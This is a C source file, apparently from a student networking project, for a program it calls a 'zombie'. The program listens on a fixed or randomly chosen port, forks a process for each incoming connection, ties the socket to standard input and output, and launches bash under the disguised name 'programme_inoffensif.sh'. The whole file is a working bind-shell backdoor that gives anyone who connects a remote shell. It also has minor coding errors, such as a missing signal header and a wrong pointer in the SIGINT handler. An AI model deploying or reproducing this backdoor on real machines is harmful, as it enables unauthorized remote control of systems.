#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#include "utils_v2.h"
#include "header.h"

#define BACKLOG 5
#define BUFFER_SIZE 1024

int* my_array_ino_process;
int number_procces =0;
int server_fd;

void child_handler (void* val_socket) {

    int id_socket = *(int *) val_socket;

    dup2(id_socket,STDIN_FILENO); // Replace the shell's standrd input
    dup2(id_socket,STDOUT_FILENO); // Replace the shell's standrd stdout
    dup2(id_socket,STDERR_FILENO); // Replace the shell's standrd error

    sclose(id_socket);
    sexecl("/bin/bash", "programme_inoffensif.sh", NULL);  

}

void handle_signal(int sig) {

    char* ctrl_c = "\x03";

    for (int i = 0; i < number_procces; ++i)
    {
        kill(my_array_ino_process[i], SIGTERM);
    }

    swrite(server_fd, &ctrl_c, strlen(ctrl_c));

    pid_t ppid = getppid();
    kill(ppid, SIGTERM);
    exit(0);
}

// Init the socket server
int initSocketServer(int port_number) {
    int  server_fd = ssocket();

    int option = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &option, sizeof(int));

    sbind(port_number , server_fd);

    // Listen for incoming connections
    slisten(server_fd, BACKLOG) ;

    printf("zombie tourne sur %d\n", port_number);

    return server_fd;
}

// Get the port number based on the command-line arguments or a random port
int get_port_number(int argc, char *argv[]) {
    int port_number;

    // If a port number is specified as a command-line argument, use that port
    if (argc > 1) {
        port_number = atoi(argv[1]);
    }
    
    // Otherwise, select a random port from the list of 10 ports
    else {
        int index = randomIntBetween(0, PORTS_COUNT-1);
        port_number = PORTS[index];
    }

    return port_number;
}

int main(int argc, char *argv[]) {

    int port_number;
    int opt = 1;


    my_array_ino_process = (int*) malloc(1 * sizeof(int));

    // Get the port number based on the command-line arguments or a random port
    port_number = get_port_number(argc, argv);
    server_fd = initSocketServer(port_number);   


    if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR | SO_REUSEPORT, &opt, sizeof(opt))) {
        perror("setsockopt failed");
        exit(EXIT_FAILURE);
    }

    signal(SIGINT, handle_signal);

    while (1) {

        int new_socket = accept(server_fd, NULL, NULL);

        pid_t childId = fork_and_run1(child_handler, &new_socket);

        number_procces++;

        my_array_ino_process = realloc(my_array_ino_process, number_procces * sizeof(int));

        my_array_ino_process[number_procces-1] = childId;

    }

    free(my_array_ino_process);
    exit(0);
}
